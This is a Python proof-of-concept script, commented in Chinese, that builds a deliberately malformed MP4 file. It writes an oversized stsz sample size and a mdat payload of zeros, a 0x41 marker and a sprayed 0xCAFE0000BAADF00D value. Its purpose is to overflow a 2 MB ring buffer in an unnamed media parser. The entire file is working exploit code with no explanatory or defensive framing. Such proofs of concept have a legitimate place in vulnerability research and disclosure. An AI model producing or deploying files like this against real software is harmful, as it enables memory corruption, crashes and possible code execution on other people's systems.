#!/usr/bin/env python3
"""构造恶意 MP4 — RingBuffer 溢出 PoC (简化版)"""
import struct, sys, hashlib

def box(fcc, payload):
    return struct.pack('>I', 8+len(payload)) + fcc + payload

def fbox(fcc, ver, flags, payload):
    return box(fcc, bytes([ver]) + struct.pack('>I',flags)[1:] + payload)

def build(output='poc_overflow.mp4', size_mb=8):
    S = size_mb * 1024 * 1024
    RING = 2 * 1024 * 1024

    # stsd → avc1 → avcC
    avcC = box(b'avcC', bytes([1,0x64,0,0x1F,0xFF,0xE1]) + struct.pack('>H',8) +
               b'\x67\x64\x00\x1F\xAC\xD9\x40\x50' + bytes([1]) + struct.pack('>H',4) + b'\x68\xEB\xEC\xB2')
    avc1 = box(b'avc1', b'\x00'*6 + struct.pack('>H',1) + b'\x00'*16 +
               struct.pack('>HH',1920,1080) + struct.pack('>II',0x480000,0x480000) +
               b'\x00'*4 + struct.pack('>H',1) + b'\x00'*32 + struct.pack('>H',0x18) +
               struct.pack('>H',0xFFFF) + avcC)
    stsd = fbox(b'stsd',0,0, struct.pack('>I',1) + avc1)
    stts = fbox(b'stts',0,0, struct.pack('>I',1) + struct.pack('>II',1,1000))
    stsz = fbox(b'stsz',0,0, struct.pack('>I',S) + struct.pack('>I',1))  # ★ sample_size!
    stsc = fbox(b'stsc',0,0, struct.pack('>I',1) + struct.pack('>III',1,1,1))

    # 占位 stco (偏移后修正)
    stco = fbox(b'stco',0,0, struct.pack('>I',1) + struct.pack('>I',0))
    stbl = box(b'stbl', stsd+stts+stsz+stsc+stco)

    vmhd = fbox(b'vmhd',0,1, b'\x00'*8)
    dref = fbox(b'dref',0,0, struct.pack('>I',1) + fbox(b'url ',0,1,b''))
    dinf = box(b'dinf', dref)
    minf = box(b'minf', vmhd+dinf+stbl)

    mdhd = fbox(b'mdhd',0,0, struct.pack('>IIII',0,0,1000,60000) + struct.pack('>HH',0x55C4,0))
    hdlr = fbox(b'hdlr',0,0, b'\x00'*4 + b'vide' + b'\x00'*12 + b'VideoHandler\x00')
    mdia = box(b'mdia', mdhd+hdlr+minf)

    tkhd = fbox(b'tkhd',0,7, struct.pack('>IIII',0,0,1,0) + struct.pack('>I',60000) +
                b'\x00'*8 + b'\x00'*8 + struct.pack('>I',0x10000)*3 +
                struct.pack('>II',1920<<16,1080<<16))
    trak = box(b'trak', tkhd+mdia)

    mvhd = fbox(b'mvhd',0,0, struct.pack('>IIII',0,0,1000,60000) +
                struct.pack('>I',0x10000) + b'\x00'*10 + struct.pack('>I',0x10000)*3 +
                b'\x00'*24 + struct.pack('>I',2))
    moov = box(b'moov', mvhd+trak)

    ftyp = box(b'ftyp', b'isom' + struct.pack('>I',0x200) + b'isomiso2avc1mp41')

    # 修正 stco 偏移 (moov 大小不变 — 只改 4 字节值)
    data_off = len(ftyp) + len(moov) + 8
    stco_fixed = fbox(b'stco',0,0, struct.pack('>I',1) + struct.pack('>I',data_off))
    # 替换 stco (大小相同)
    stbl_fixed = box(b'stbl', stsd+stts+stsz+stsc+stco_fixed)
    minf_fixed = box(b'minf', vmhd+dinf+stbl_fixed)
    mdia_fixed = box(b'mdia', mdhd+hdlr+minf_fixed)
    trak_fixed = box(b'trak', tkhd+mdia_fixed)
    moov_fixed = box(b'moov', mvhd+trak_fixed)
    assert len(moov_fixed) == len(moov), f'moov size changed: {len(moov_fixed)} != {len(moov)}'

    # mdat payload
    fill = b'\x00' * RING
    marker = b'\x41' * (2*1024*1024)
    spray_val = struct.pack('<Q', 0xCAFE0000BAADF00D)
    remaining = S - RING - len(marker)
    spray = spray_val * (remaining // 8)
    payload = (fill + marker + spray)[:S]

    mdat = box(b'mdat', payload)
    mp4 = ftyp + moov_fixed + mdat

    with open(output,'wb') as f:
        f.write(mp4)

    sha = hashlib.sha256(mp4).hexdigest()[:16]
    print(f'{output}: {len(mp4)} bytes ({len(mp4)/2**20:.1f} MB) sha={sha}')
    print(f'  stsz sample_size = {S:#x} ({size_mb} MB)')
    print(f'  stco data_offset = {data_off:#x}')
    print(f'  RingBuffer = 2 MB, 预期溢出 = {size_mb-4} MB')
    print(f'  payload: [{RING>>20}MB zeros][2MB 0x41][{remaining>>20}MB spray]')
    return output

if __name__ == '__main__':
    out = sys.argv[1] if len(sys.argv)>1 else 'poc_overflow.mp4'
    mb = int(sys.argv[2]) if len(sys.argv)>2 else 8
    build(out, mb)
